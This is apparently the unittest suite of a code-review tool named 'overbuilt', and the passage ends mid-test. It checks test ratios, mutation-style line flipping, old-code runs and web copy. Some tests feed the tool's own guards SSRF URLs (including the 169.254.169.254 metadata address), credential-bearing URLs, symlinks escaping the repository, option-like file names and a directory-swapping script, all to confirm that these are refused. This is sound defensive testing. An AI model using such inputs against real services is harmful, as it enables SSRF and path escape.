"""One test per behaviour a user relies on. Each builds a tiny real git repository."""
import json
import os
import shutil
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

from overbuilt import audit_check, break_check, common, old_check, orphans_check, process_check, rules_check, tests_check, words_check  # noqa: E402
from overbuilt.common import DEFAULTS, Fail, load_config  # noqa: E402


MADE: list[Path] = []


def tearDownModule():
    for d in MADE:
        shutil.rmtree(d, ignore_errors=True) if d.is_dir() else d.unlink(missing_ok=True)


def repo(files: dict, change: dict) -> Path:
    d = Path(tempfile.mkdtemp(prefix="overbuilt-test-"))
    MADE.append(d)

    def git(*a):
        subprocess.run(["git", "-c", "user.name=t", "-c", "user.email=t@example.invalid", *a], cwd=d, check=True,
                       capture_output=True)

    def write(fs):
        for name, text in fs.items():
            (d / name).parent.mkdir(parents=True, exist_ok=True)
            (d / name).write_text(text)

    git("init", "-q", "-b", "main")
    write(files)
    git("add", "-A")
    git("commit", "-q", "-m", "base")
    git("checkout", "-q", "-b", "change")
    write(change)
    git("add", "-A")
    git("commit", "-q", "-m", "change")
    return d


def commit(d: Path, message: str) -> None:
    subprocess.run(["git", "-c", "user.name=t", "-c", "user.email=t@example.invalid", "commit", "-qm", message],
                   cwd=d, check=True, capture_output=True)


SHOP = "def free_shipping(total):\n    return total >= 100\n"
GOOD_TEST = ("import unittest\nfrom shop import free_shipping\n\n\nclass T(unittest.TestCase):\n"
             "    def test_boundary(self):\n        self.assertTrue(free_shipping(100))\n"
             "        self.assertFalse(free_shipping(99))\n\n\nunittest.main()\n")
WEAK_TEST = GOOD_TEST.replace("free_shipping(100)", "free_shipping(500)").replace("free_shipping(99)", "free_shipping(1)")


class Tests(unittest.TestCase):
    def test_a_change_with_more_test_than_code_is_flagged_and_a_balanced_one_is_not(self):
        padded = "\n".join(f"def test_case_{i}():\n    assert True\n" for i in range(12))
        heavy = repo({"shop.py": "x = 1\n"}, {"shop.py": SHOP, "tests/test_shop.py": padded})
        r = tests_check.run("main", DEFAULTS, heavy)
        self.assertGreater(r["ratio"], 1.0)
        self.assertTrue(any("budget" in f for f in r["flags"]), r["flags"])
        self.assertEqual(tests_check.run("main", DEFAULTS, heavy / "tests")["lines"], r["lines"],
                         "the answer must not depend on which directory you stand in")
        light = repo({"shop.py": "x = 1\n"}, {"shop.py": SHOP + SHOP.replace("free", "paid") * 3,
                                               "tests/test_shop.py": "def test_boundary():\n    assert True\n"})
        self.assertEqual(tests_check.run("main", DEFAULTS, light)["flags"], [])

    def test_a_new_test_that_repeats_an_existing_one_is_named(self):
        d = repo({"shop.py": SHOP, "tests/test_shop.py": "def test_free_shipping_at_boundary():\n    assert True\n"},
                 {"shop.py": SHOP + "y = 2\n" * 9,
                  "tests/test_shop.py": "def test_free_shipping_at_boundary():\n    assert True\n\n\n"
                                        "def test_free_shipping_boundary():\n    assert True\n"})
        flags = tests_check.run("main", DEFAULTS, d)["flags"]
        self.assertEqual(len(flags), 1, flags)
        self.assertIn("'test_free_shipping_boundary' reads like the existing test 'test_free_shipping_at_boundary'", flags[0])

    def test_break_check_tells_a_suite_that_notices_from_one_that_does_not(self):
        cmd = [sys.executable, "-c", "import runpy, sys; sys.path.insert(0, '.'); "
               "runpy.run_path('tests/test_shop.py', run_name='__main__')"]
        for test_file, outcome in ((GOOD_TEST, "noticed"), (WEAK_TEST, "unnoticed")):
            d = repo({"shop.py": "x = 1\n"}, {"shop.py": SHOP, "tests/test_shop.py": test_file})
            r = break_check.run("main", cmd, DEFAULTS, d)
            self.assertEqual([x["outcome"] for x in r["results"]], [outcome], r)
            self.assertEqual((d / "shop.py").read_text(), SHOP, "the working tree must be left alone")
            trees = subprocess.run(["git", "worktree", "list"], cwd=d, capture_output=True, text=True).stdout
            self.assertEqual(len(trees.splitlines()), 1, "no worktree may be left behind")

    def test_break_check_reports_a_timeout_and_a_missing_command_as_what_they_are(self):
        d = repo({"shop.py": "x = 1\n"}, {"shop.py": SHOP, "slow.py": "import os, time\n"
                 "time.sleep(0 if '>= 100' in open('shop.py').read() else 30)\n"})
        r = break_check.run("main", [sys.executable, "slow.py"], dict(DEFAULTS, break_timeout=2, break_samples=1), d)
        self.assertEqual((r["noticed"], r["unnoticed"], r["timeout"]), (0, 0, 1), r)
        with self.assertRaises(Fail):
            break_check.run("main", ["no-such-test-runner-xyz"], DEFAULTS, d)
        # A crash is not a failed test: exit 3 when only exit 1 means "a test failed".
        crash = [sys.executable, "-c", "import sys; sys.exit(0 if '>= 100' in open('shop.py').read() else 3)"]
        r = break_check.run("main", crash, dict(DEFAULTS, break_samples=1), d)
        self.assertEqual((r["noticed"], r["unclear"]), (0, 1), r)
        # A suite that fails for its own reasons after the first run proves nothing about the line.
        (d / "flaky.py").write_text("import os, sys\nn = os.path.exists('.ran')\nopen('.ran', 'w').close()\nsys.exit(1 if n else 0)\n")
        subprocess.run(["git", "add", "flaky.py"], cwd=d, check=True)
        subprocess.run(["git", "-c", "user.name=t", "-c", "user.email=t@example.invalid", "commit", "-qm", "flaky"],
                       cwd=d, check=True)
        r = break_check.run("main", [sys.executable, "flaky.py"], dict(DEFAULTS, break_samples=1), d)
        self.assertEqual((r["noticed"], r["unclear"]), (0, 1), r)
        for bad_n in (0, -1):
            with self.assertRaises(Fail, msg=bad_n):
                break_check.run("main", [sys.executable, "-c", "pass"], DEFAULTS, d, samples=bad_n)
        rendered_left = break_check.render({
            "candidates": 0, "results": [], "noticed": 0, "unnoticed": 0,
            "timeout": 0, "unclear": 0, "left_behind": "/tmp/stale tree",
            "cleanup_note": "git worktree list failed; verify removal",
        })
        self.assertIn("git worktree list failed", rendered_left)
        self.assertIn("git worktree remove --force '/tmp/stale tree'", rendered_left)
        from unittest import mock
        stale_tmp = Path(tempfile.mkdtemp(prefix="overbuilt-left-"))
        MADE.append(stale_tmp)
        with mock.patch.object(break_check.tempfile, "mkdtemp", return_value=str(stale_tmp)), \
             mock.patch.object(break_check, "repo_root", return_value=d), \
             mock.patch.object(break_check, "added_lines", return_value={}), \
             mock.patch.object(break_check, "_resolve_links", return_value=[]), \
             mock.patch.object(break_check, "git", side_effect=["", "worktree /other\n"]), \
             mock.patch.object(break_check, "Copy", return_value=mock.Mock()), \
             mock.patch.object(break_check, "_run", return_value=("pass", "")), \
             mock.patch.object(break_check.shutil, "rmtree"), \
             mock.patch.object(break_check.subprocess, "run", return_value=mock.Mock(returncode=1)):
            left_res = break_check.run("main", [sys.executable, "-c", "pass"], DEFAULTS, d)
        self.assertEqual(left_res["left_behind"], str(stale_tmp))
        self.assertFalse(left_res["left_registered"])
        self.assertIn("exited 1", left_res["cleanup_note"])
        self.assertIn(f": remove {stale_tmp}", break_check.render(left_res))
        self.assertNotIn("git worktree remove --force", break_check.render(left_res))
        gone_tmp = Path(tempfile.mkdtemp(prefix="overbuilt-gone-"))
        with mock.patch.object(break_check.tempfile, "mkdtemp", return_value=str(gone_tmp)), \
             mock.patch.object(break_check, "repo_root", return_value=d), \
             mock.patch.object(break_check, "added_lines", return_value={}), \
             mock.patch.object(break_check, "_resolve_links", return_value=[]), \
             mock.patch.object(break_check, "git", side_effect=["", "worktree /other\n"]), \
             mock.patch.object(break_check, "Copy", return_value=mock.Mock()), \
             mock.patch.object(break_check, "_run", return_value=("pass", "")), \
             mock.patch.object(break_check.subprocess, "run", return_value=mock.Mock(returncode=1)):
            gone_res = break_check.run("main", [sys.executable, "-c", "pass"], DEFAULTS, d)
        self.assertEqual(gone_res["left_behind"], "")

    def test_old_check_tells_tests_that_need_the_change_from_tests_that_pass_without_it(self):
        was = SHOP.replace("100", "50")
        one = [sys.executable, "-c", "import runpy, sys; sys.path.insert(0, '.'); "
               "runpy.run_path('tests/test_shop.py', run_name='__main__')"]
        for test_file, outcome in ((GOOD_TEST, "noticed"), (WEAK_TEST, "unnoticed")):
            d = repo({"shop.py": was}, {"shop.py": SHOP, "tests/test_shop.py": test_file})
            r = old_check.run("main", one, DEFAULTS, d)
            self.assertEqual((r["outcome"], r["test_files"]), (outcome, ["tests/test_shop.py"]), r)
            self.assertEqual(old_check.flagged(r), outcome == "unnoticed")
            self.assertEqual((d / "shop.py").read_text(), SHOP, "the working tree must be left alone")
            trees = subprocess.run(["git", "worktree", "list"], cwd=d, capture_output=True, text=True).stdout
            self.assertEqual(len(trees.splitlines()), 1, "no worktree may be left behind")
        # d now holds the weak test: the command line reports it, and fails only when asked to.
        cli = lambda *a: subprocess.run([sys.executable, "-P", "-m", "overbuilt", "old", *a, "--", *one], cwd=d,
                                        capture_output=True, text=True, env=dict(os.environ, PYTHONPATH=str(ROOT)))
        self.assertEqual((cli().returncode, cli("--strict").returncode), (0, 1))
        self.assertIn("pass on the old code too", cli().stdout)
        # Nothing to compare: said, not flagged.
        for change in ({"shop.py": SHOP}, {"tests/test_shop.py": GOOD_TEST}):
            r = old_check.run("main", one, DEFAULTS, repo({"shop.py": was}, change))
            self.assertEqual((r["outcome"], old_check.flagged(r)), ("skipped", False), r)
            self.assertIn("old: skipped: this change touches no ", old_check.render(r))
        # Deleting code is a code change: a test added beside a deletion is still measured.
        d = repo({"shop.py": SHOP, "gone.py": "y = 1\n"}, {"tests/test_shop.py": WEAK_TEST})
        subprocess.run(["git", "rm", "-q", "gone.py"], cwd=d, check=True)
        commit(d, "delete")
        self.assertEqual(old_check.run("main", one, DEFAULTS, d)["outcome"], "unnoticed")

    def test_old_check_hands_only_the_changed_test_files_to_the_command_and_refuses_links_out(self):
        was = SHOP.replace("100", "50")
        # Runs each file it is given; given none, or the always-failing unchanged file, it cannot pass.
        each = [sys.executable, "-c", "import runpy, sys; sys.path.insert(0, '.'); ps = sys.argv[1:]; "
                "sys.argv = sys.argv[:1]; assert ps == ['./tests/test_shop.py'], ps; "
                "runpy.run_path(ps[0], run_name='__main__')"]
        d = repo({"shop.py": was, "tests/test_other.py": "raise SystemExit(1)\n"},
                 {"shop.py": SHOP, "tests/test_shop.py": GOOD_TEST})
        with self.assertRaises(Fail):
            old_check.run("main", each, DEFAULTS, d)
        r = old_check.run("main", each + ["{tests}"], DEFAULTS, d)
        self.assertEqual((r["outcome"], r["test_files"], r["not_copied"]), ("noticed", ["tests/test_shop.py"], []), r)
        # A tracked link that leads out of the repository, the same before and after: nothing is run.
        d = repo({"shop.py": was}, {"shop.py": SHOP, "tests/test_shop.py": GOOD_TEST})
        subprocess.run(["git", "checkout", "-q", "main"], cwd=d, check=True)
        os.symlink("/etc/hostname", d / "host")
        subprocess.run(["git", "add", "host"], cwd=d, check=True)
        commit(d, "link")
        subprocess.run(["git", "checkout", "-q", "change"], cwd=d, check=True)
        subprocess.run(["git", "-c", "user.name=t", "-c", "user.email=t@example.invalid", "merge", "-q", "main"],
                       cwd=d, check=True, capture_output=True)
        r = old_check.run("main", each + ["{tests}"], DEFAULTS, d)
        self.assertEqual(old_check.render(r),
                         "old: skipped: the change tracks a link that leads out of the repository (host); not run")
        # A test file whose name starts with a dash or an @ reaches the command as a file, not as an option.
        d = repo({"shop.py": was}, {"shop.py": SHOP, "--version.test.py": "pass\n", "@args.test.py": "pass\n"})
        seen = d.parent / (d.name + "-args")
        MADE.append(seen)
        note = [sys.executable, "-c", "import sys; open(sys.argv[1], 'a').write(' '.join(sys.argv[2:]) + '\\n')",
                str(seen), "{tests}"]
        old_check.run("main", note, DEFAULTS, d)
        self.assertEqual(seen.read_text(), "./--version.test.py ./@args.test.py\n" * 2)

    def test_old_check_never_writes_or_runs_through_a_link_in_the_old_code(self):
        was = SHOP.replace("100", "50")
        outside = Path(tempfile.mkdtemp(prefix="overbuilt-outside-"))
        MADE.append(outside)
        mark = [sys.executable, "-c", "open('ran-here', 'w').close(); open('output/result', 'w').close()"]

        def history(link_target):
            """Old code: tests/, sub/ and output/ are links. The change makes them real folders and adds tests."""
            d = repo({"shop.py": was}, {"shop.py": SHOP})
            subprocess.run(["git", "checkout", "-q", "main"], cwd=d, check=True)
            (d / "real").mkdir()
            (d / "real" / "keep.py").write_text("y = 1\n")
            for name in ("tests", "sub", "output"):
                os.symlink(link_target, d / name)
            subprocess.run(["git", "add", "tests", "sub", "output", "real"], cwd=d, check=True)
            commit(d, "links")
            subprocess.run(["git", "checkout", "-q", "-b", "folders"], cwd=d, check=True)
            for name in ("tests", "sub", "output"):
                (d / name).unlink()
                (d / name / "output").mkdir(parents=True)
                (d / name / "output" / "keep.py").write_text("y = 1\n")
            (d / "tests" / "test_shop.py").write_text("pass\n")
            (d / "test_top.py").write_text("pass\n")
            (d / "shop.py").write_text(SHOP)
            subprocess.run(["git", "add", "tests", "sub", "output", "test_top.py", "shop.py"], cwd=d, check=True)
            commit(d, "real folders")
            return d

        # Wherever the links led, out of the repository or to a folder inside it: nothing is run or written.
        for target, kept in ((outside, outside), ("real", None), ("..", None)):
            d = history(target)
            for where in (d, d / "sub"):
                r = old_check.run("main", mark, DEFAULTS, where)
                self.assertEqual((r["outcome"], r["why"], old_check.flagged(r)),
                                 ("skipped", "the change and the old code do not track the same links (output); not run", False))
            self.assertEqual(sorted(p.name for p in (kept or d / "real").iterdir()), [] if kept else ["keep.py"])

    def test_old_check_in_a_commit_hook_leaves_the_commit_being_made_alone(self):
        d = repo({"shop.py": SHOP.replace("100", "50")}, {"shop.py": SHOP, "tests/test_shop.py": GOOD_TEST})
        hook = d / ".git" / "hooks" / "pre-commit"
        hook.write_text(f"#!/bin/sh\nPYTHONPATH='{ROOT}' exec '{sys.executable}' -P -m overbuilt old --base main -- "
                        f"'{sys.executable}' -c \"import runpy, sys; sys.path.insert(0, '.'); "
                        "runpy.run_path('tests/test_shop.py', run_name='__main__')\"\n")
        hook.chmod(0o755)
        # The repository's own checkout hook must not run for the temporary worktrees, in old or in break.
        ran = d / "checkout-hook-ran"
        (d / ".git" / "hooks" / "post-checkout").write_text(f"#!/bin/sh\necho ran >> '{ran}'\n")
        (d / ".git" / "hooks" / "post-checkout").chmod(0o755)
        one = [sys.executable, "-c", "import runpy, sys; sys.path.insert(0, '.'); "
               "runpy.run_path('tests/test_shop.py', run_name='__main__')"]
        self.assertEqual(old_check.run("main", one, DEFAULTS, d)["outcome"], "noticed")
        self.assertEqual(break_check.run("main", one, DEFAULTS, d)["noticed"], 1)
        self.assertFalse(ran.exists(), "a post-checkout hook ran for a temporary worktree")
        (d / "shop.py").write_text(SHOP + "# edited\n")
        r = subprocess.run(["git", "-c", "user.name=t", "-c", "user.email=t@example.invalid", "commit", "-qam", "edit"],
                           cwd=d, capture_output=True, text=True)
        self.assertIn("noticed   the tests fail on the old code", r.stdout + r.stderr)
        shown = subprocess.run(["git", "show", "HEAD:shop.py"], cwd=d, capture_output=True, text=True).stdout
        self.assertEqual(shown, SHOP + "# edited\n", "the commit must hold what was committed, not the old code")

    def test_old_check_gives_both_runs_the_same_files_as_a_checkout_writes_them(self):
        was = SHOP.replace("100", "50")
        d = repo({"shop.py": was, ".gitattributes": "*.test.txt text eol=crlf\n", "test_dir.py/keep": "1\n"},
                 {"shop.py": SHOP, "a.test.txt": "line\n"})
        subprocess.run(["git", "rm", "-rq", "test_dir.py"], cwd=d, check=True)
        (d / "test_dir.py").write_text("pass\n")
        subprocess.run(["git", "add", "test_dir.py"], cwd=d, check=True)
        commit(d, "a test file where a folder was")
        crlf = [sys.executable, "-c", "import sys; sys.exit(0 if b'\\r\\n' in open('a.test.txt', 'rb').read() else 1)"]
        r = old_check.run("main", crlf, DEFAULTS, d)
        self.assertEqual((r["outcome"], r["test_files"], r["not_copied"]), ("unnoticed", ["a.test.txt"], ["test_dir.py"]), r)

    def test_settings_that_would_switch_a_check_off_are_refused(self):
        d = Path(tempfile.mkdtemp(prefix="overbuilt-test-"))
        MADE.append(d)
        for bad in ("break_samples = 0", "test_ratio_budget = nan", "break_timeout = 1.5", "no_such_key = 1",
                    'words_never_flag = [""]', 'words_never_flag = ["   "]', 'words_never_flag = ["."]',
                    'words_never_flag = ["\\u0000"]', 'words_never_flag = ["\\u200b"]', 'words_never_flag = [123]'):
            (d / ".overbuilt.toml").write_text(bad + "\n")
            with self.assertRaises(Fail, msg=bad):
                load_config(d)
        (d / "ok.html").write_text("<p>Plain.</p>\n")
        (d / ".overbuilt.toml").write_text("test_ratio_budget = 1" + "0" * 309 + "\n")
        with self.assertRaises(Fail):
            load_config(d)
        over = subprocess.run([sys.executable, "-m", "overbuilt", "words", "ok.html"], cwd=d,
                              env={**__import__("os").environ, "PYTHONPATH": str(ROOT)},
                              capture_output=True, text=True)
        self.assertEqual(over.returncode, 2)
        self.assertEqual(len(over.stderr.splitlines()), 1, over.stderr)
        self.assertIn("test_ratio_budget", over.stderr)
        self.assertNotIn("Traceback", over.stderr)
        (d / ".overbuilt.toml").write_text("break_timeout = 1" + "0" * 309 + "\n")
        with self.assertRaises(Fail, msg="a whole-number setting too large to be a float"):
            load_config(d)
        (d / ".overbuilt.toml").write_text("test_ratio_budget = 0.5\n")
        self.assertEqual(load_config(d)["test_ratio_budget"], 0.5)
        outside_cfg = Path(tempfile.mkdtemp(prefix="overbuilt-cfg-")) / "ext.toml"
        MADE.append(outside_cfg.parent)
        outside_cfg.write_text("test_ratio_budget = 2.0\n")
        (d / ".overbuilt.toml").unlink()
        (d / ".overbuilt.toml").symlink_to(outside_cfg)
        with self.assertRaises(Fail):
            load_config(d)

    def test_a_diff_line_that_looks_like_a_file_header_cannot_redirect_the_break_check(self):
        # " and " in the path makes the symlink's own diff line flippable, so the link is a real candidate.
        outside = Path(tempfile.mkdtemp(prefix="overbuilt-test and ")) / "outside.py"
        MADE.append(outside.parent)
        outside.write_text("keep = 1 == 1\n")
        body = f"a = 1\n++ b/{outside}\nkeep = 1 == 1\n"
        d = repo({"my file.py": "a = 1\n"}, {"my file.py": body, "link.py": ""})
        (d / "link.py").unlink()
        (d / "link.py").symlink_to(outside)
        subprocess.run(["git", "-c", "user.name=t", "-c", "user.email=t@example.invalid", "commit", "-qam", "link"],
                       cwd=d, check=True)
        from overbuilt.common import added_lines
        self.assertEqual(added_lines("main", d)["my file.py"],
                         [(2, f"++ b/{outside}"), (3, "keep = 1 == 1")])
        r = break_check.run("main", [sys.executable, "-c", "pass"], DEFAULTS, d)
        self.assertEqual({x["file"] for x in r["results"]}, {"my file.py"}, r)
        self.assertEqual(outside.read_text(), "keep = 1 == 1\n", "a file outside the repository was written")
        self.assertTrue(any(p == "link.py" for p, rows in added_lines("main", d).items()
                            if any(break_check.flip(t, p) for _, t in rows)), "the link must be a candidate")

    def test_a_test_run_that_swaps_the_copy_for_the_real_checkout_cannot_overwrite_your_work(self):
        code = "ok = 1 == 1\n"
        d = repo({"a.txt": "x\n"}, {"shop.py": code})
        swap = ("import os\nhere = os.getcwd()\nif '!=' in open('shop.py').read() and not os.path.islink(here):\n"
                f"    os.rename(here, here + '.moved'); os.symlink({str(d)!r}, here)\n")
        (d / "t.py").write_text(swap)
        subprocess.run(["git", "add", "t.py"], cwd=d, check=True)
        subprocess.run(["git", "-c", "user.name=t", "-c", "user.email=t@example.invalid", "commit", "-qm", "t"],
                       cwd=d, check=True)
        (d / "shop.py").write_text("ok = 1 == 1  # uncommitted work\n")
        with self.assertRaises(Fail):
            break_check.run("main", [sys.executable, "t.py"], dict(DEFAULTS, break_samples=1), d)
        self.assertIn("uncommitted work", (d / "shop.py").read_text())

    def test_a_script_is_still_runnable_after_its_line_was_broken_and_restored(self):
        script = "#!/usr/bin/env python3\nimport sys\nsys.exit(0 if 1 == 1 else 1)\n"
        d = repo({"a.txt": "x\n"}, {"run.py": script})
        (d / "run.py").chmod(0o755)
        subprocess.run(["git", "-c", "user.name=t", "-c", "user.email=t@example.invalid", "commit", "-qam", "x"],
                       cwd=d, check=True)
        r = break_check.run("main", ["./run.py"], DEFAULTS, d)
        self.assertEqual([x["outcome"] for x in r["results"]], ["noticed"], r)

    def test_break_check_does_not_treat_a_redirect_as_a_comparison(self):
        self.assertIsNone(break_check.flip("echo hi > out.txt", "deploy.sh"))
        self.assertIsNone(break_check.flip("echo hi 2>/dev/null", "notes.py"))
        self.assertEqual(break_check.flip("if a > b:", "shop.py"), "if a >= b:")

    def test_process_check_flags_review_longer_than_the_change(self):
        note = {"body": "word " * 400, "createdAt": "2026-01-02T00:00:00Z"}
        pr = {"number": 1, "title": "t", "additions": 10, "deletions": 2,
              "files": [{"path": "README.md", "additions": 10, "deletions": 2}],
              "comments": [note, note], "reviews": [], "commits": [{"committedDate": "2026-01-01T00:00:00Z"}]}
        flags = process_check.measure(pr)["flags"]
        self.assertTrue(any("800 words of notes for 12 changed lines" in f for f in flags), flags)
        self.assertTrue(any("no code or config changed" in f for f in flags), flags)
        pr["comments"] = [{"body": "looks right", "createdAt": "2026-01-02T00:00:00Z"}]
        self.assertEqual(process_check.measure(pr)["flags"], [], "a short note on the same change is fine")

    def test_words_check_finds_what_a_visitor_did_not_need_and_leaves_plain_copy_alone(self):
        page = ("<html><head><title>x</title><style>p{}</style></head><body><h1>Maps of the coast</h1>"
                "<p>Forty hand-drawn charts from Maine to Georgia.</p><p>Zero trackers. Always verify the data "
                "independently.</p><script>var a = 'Welcome to nothing';</script></body></html>")
        r = words_check.check(page)
        kinds = [f["kind"] for f in r["flagged"]]
        self.assertEqual(sorted(kinds), ["disclaimer", "reassurance nobody asked for"], r["flagged"])
        self.assertEqual(r["words"], 18, "script and style text is not what a visitor reads")

    def test_the_command_line_reports_and_only_fails_when_asked_to(self):
        with tempfile.NamedTemporaryFile("w", suffix=".html", delete=False) as f:
            f.write("<p>Welcome to our site. This page is a list of maps.</p>")
        MADE.append(Path(f.name))
        run = lambda *a: subprocess.run([sys.executable, "-m", "overbuilt", *a], cwd=ROOT, capture_output=True, text=True)
        self.assertEqual(run("words", f.name).returncode, 0)
        strict = run("words", "--strict", "--json", f.name)
        self.assertEqual(strict.returncode, 1)
        self.assertEqual(len(json.loads(strict.stdout)[f.name]["flagged"]), 2)
        for bad in (["words", "/no/such/file.html"], ["words", "http://bad host/"], ["words", "https://[::1"], ["words", f.name, "--judge", "'"],
                    ["words", f.name, "--judge", " "]):
            r = run(*bad)
            self.assertEqual((r.returncode, "Traceback" in r.stderr), (2, False), bad)

    def test_rules_check_flags_long_agent_files_and_ignores_symlinks(self):
        outside = Path(tempfile.mkdtemp(prefix="overbuilt-rules-out-")) / "secret.md"
        MADE.append(outside.parent)
        outside.write_text("line\n" * 200)
        d = repo({"AGENTS.md": "rule\n" * 120, "CLAUDE.md": "short\n" * 10}, {"README.md": "hi\n"})
        (d / "GEMINI.md").symlink_to(outside)
        (d / ".cursorrules").write_bytes(b"rule\r" * 101)
        r = rules_check.run(DEFAULTS, d)
        self.assertEqual([(f["file"], f["lines"]) for f in r["files"]],
                         [("AGENTS.md", 120), ("CLAUDE.md", 10), (".cursorrules", 101)])
        self.assertEqual(len(r["flags"]), 2)
        self.assertTrue(any(".cursorrules" in f for f in r["flags"]))
        with self.assertRaises(Fail):
            rules_check.run(dict(DEFAULTS, agent_rule_files=["../escape.md"]), d)
        with self.assertRaises(Fail):
            rules_check.run(dict(DEFAULTS, agent_rule_files=["bad\x00name.md"]), d)

    def test_rules_check_validates_design_md_budget_and_front_matter(self):
        d_ok = repo({"DESIGN.md": "---\nname: Demo\n---\n# Design\n"}, {"README.md": "hi\n"})
        r_ok = rules_check.run(DEFAULTS, d_ok)
        self.assertEqual(r_ok["flags"], [])
        self.assertEqual([(f["file"], f["lines"], f["yaml_front_matter"]) for f in r_ok["design_files"]],
                         [("DESIGN.md", 4, True)])
        self.assertIn("DESIGN.md 4L", rules_check.render(r_ok))

        for content in (
            "\ufeff---\nname: Bom\n---\n# Design\n",
            "---\nname: Dots\n...\n# Design\n",
        ):
            d_var = repo({"DESIGN.md": content}, {"README.md": "hi\n"})
            self.assertEqual(rules_check.run(DEFAULTS, d_var)["flags"], [], content)

        for bad_fm in (
            "---\n---\n# Empty\n",
            "---\n   \n---\n# Whitespace\n",
            "---\n# Heading\n\nProse only.\n---\n",
            "   ---\nname: Indented\n   ---\n# Body\n",
            "---\nname: Unclosed\n# Body\n",
            "---\nname: Bad\u2028---\n# Body\n",
        ):
            d_fm = repo({"DESIGN.md": bad_fm}, {"README.md": "hi\n"})
            self.assertTrue(any("missing YAML front matter" in f for f in rules_check.run(DEFAULTS, d_fm)["flags"]), bad_fm)

        d_long = repo({"DESIGN.md": "---\nname: Long\n---\n" + "line\n" * 200}, {"README.md": "hi\n"})
        long_flags = rules_check.run(DEFAULTS, d_long)["flags"]
        self.assertEqual(len(long_flags), 1, long_flags)
        self.assertIn("design budget 200", long_flags[0])

        outside = Path(tempfile.mkdtemp(prefix="overbuilt-design-out-")) / "secret.md"
        MADE.append(outside.parent)
        outside.write_text("---\nname: Outside\n---\n")
        d_sym = repo({"README.md": "base\n"}, {"README.md": "hi\n"})
        (d_sym / "DESIGN.md").symlink_to(outside)
        self.assertEqual(rules_check.run(DEFAULTS, d_sym)["design_files"], [])

        with self.assertRaises(Fail):
            rules_check.run(dict(DEFAULTS, design_rule_files=["../escape.md"]), d_ok)

    def test_tests_check_flags_mock_heavy_additions_and_lists_new_test_names(self):
        mock_test = ("def test_saves_order():\n    a = Mock()\n    b = MagicMock()\n"
                     "    c = patch('db.save')\n    d = patch('mail.send')\n    assert a is not None\n")
        d = repo({"app.py": "x = 1\n"}, {"app.py": "x = 1\n" + "y = 2\n" * 20, "tests/test_app.py": mock_test})
        r = tests_check.run("main", DEFAULTS, d)
        self.assertTrue(any("mocks vs" in f for f in r["flags"]), r["flags"])
        self.assertIn("new tests: tests/test_app.py:1 test_saves_order", tests_check.render(r))
        balanced = ("def test_http_patch():\n    a = Mock()\n    b = Mock()\n    c = Mock()\n    d = Mock()\n"
                    "    client.patch('/a'); client.patch('/b'); client.patch('/c'); client.patch('/d')\n"
                    "    self.assertIs(a, a); self.assertEqual(1, 1); self.assertTrue(True); assert b\n")
        d2 = repo({"app.py": "x = 1\n"}, {"app.py": "x = 1\n" + "y = 2\n" * 20, "tests/test_app.py": balanced})
        self.assertEqual(tests_check.run("main", DEFAULTS, d2)["flags"], [])

    def test_words_check_catches_draft_notes_and_enforces_local_only(self):
        page = ("<p>Business valuation basics: reference note.</p>"
                "<p>No primary source was opened. Could not verify.</p>"
                "<p>Work in progress.</p><p>Replace the placeholder with your account ID.</p>")
        r = words_check.check(page)
        kinds = [f["kind"] for f in r["flagged"]]
        self.assertIn("draft or note text", kinds)
        self.assertIn("how the page was made", kinds)
        self.assertEqual(len(r["flagged"]), 4, r["flagged"])
        d = Path(tempfile.mkdtemp(prefix="overbuilt-words-"))
        MADE.append(d)
        (d / "ok.html").write_text("<p>Plain copy.</p>")
        (d / "link.html").symlink_to(ROOT / "README.md")
        self.assertIn("Plain copy", words_check.read("ok.html", local_only=True, root=d))
        for bad in ("https://example.com/", "../README.md", str(d / "ok.html"), "link.html"):
            with self.assertRaises(Fail, msg=bad):
                words_check.read(bad, local_only=True, root=d)
        from unittest import mock
        for ssrf_url in ("http://127.0.0.1/", "http://169.254.169.254/latest/", "HTTPS://[::1]/"):
            with self.assertRaisesRegex(Fail, "non-public", msg=ssrf_url):
                words_check.read(ssrf_url)
        with self.assertRaisesRegex(Fail, "percent-encoding|credentials"):
            words_check.read("http://8.8.8.8%2eevil.example/")
        with self.assertRaises(Fail) as cm_cred:
            words_check.read("https://u:pw@example.org/")
        self.assertNotIn("pw", str(cm_cred.exception))
        import urllib.request as _ur
        for rebind_url in ("http://example.org/", "https://example.org/"):
            fake_sock = mock.MagicMock()
            fake_sock.getpeername.return_value = ("127.0.0.1", 443)
            with mock.patch.object(common, "validate_url", side_effect=lambda u, **kw: u), \
                 mock.patch.object(_ur, "getproxies", return_value={}), \
                 mock.patch("socket.create_connection", return_value=fake_sock):
                with self.assertRaisesRegex(ValueError, "non-public", msg=rebind_url):
                    common.open_url(_ur.Request(rebind_url), timeout=1)
            fake_sock.close.assert_called_once()
        with mock.patch.object(words_check, "_open_url") as m_open:
            resp = mock.MagicMock()
            resp.read.return_value = b"x" * (words_check._MAX_BODY_BYTES + 1)
            m_open.return_value.__enter__.return_value = resp
            with self.assertRaises(Fail) as cm:
                words_check.read("https://u:pw@example.org/")
            self.assertNotIn("pw", str(cm.exception))
            self.assertIn("<redacted>", str(cm.exception))
        with mock.patch.object(words_check, "_open_url", side_effect=OSError("fail https://u:p/w@example.org/")):
            with self.assertRaises(Fail) as cm:
                words_check.read("https://u:p/w@example.org/")
            self.assertNotIn("p/w", str(cm.exception))

    def test_action_yml_is_valid_yaml_and_runs_cleanly_with_stop_commands(self):
        import os
        raw = (ROOT / "action.yml").read_text()
        try:
            import yaml  # type: ignore
            doc = yaml.safe_load(raw)
            script = doc["runs"]["steps"][0]["run"]
        except ImportError:
            _, script = raw.split("run: |\n", 1)
            script = "\n".join(ln[8:] if ln.startswith("        ") else ln for ln in script.splitlines())
        d = repo({"app.py": "x = 1\n", "page.html": "<p>Work in progress.</p>\n"},
                 {"app.py": "x = 1\n" + "y = 2\n" * 5, "AGENTS.md": "rule\n" * 10})
        summary = d / "summary.md"
        env = {**os.environ, "ACTION_PATH": str(ROOT), "INPUT_BASE": "main", "PR_BASE": "",
               "INPUT_STRICT": "false", "WORDS_TARGETS": "page.html\n", "GITHUB_STEP_SUMMARY": str(summary)}
        res = subprocess.run(["bash", "-c", script], cwd=d, env=env, capture_output=True, text=True)
        self.assertEqual(res.returncode, 0, res.stderr)
        self.assertEqual(res.stderr, "")
        self.assertIn("::stop-commands::", res.stdout)
        self.assertIn("audit:", summary.read_text())
        self.assertIn("draft or note text", summary.read_text())
        body = [ln for ln in summary.read_text().splitlines() if ln and ln != "### overbuilt report"]
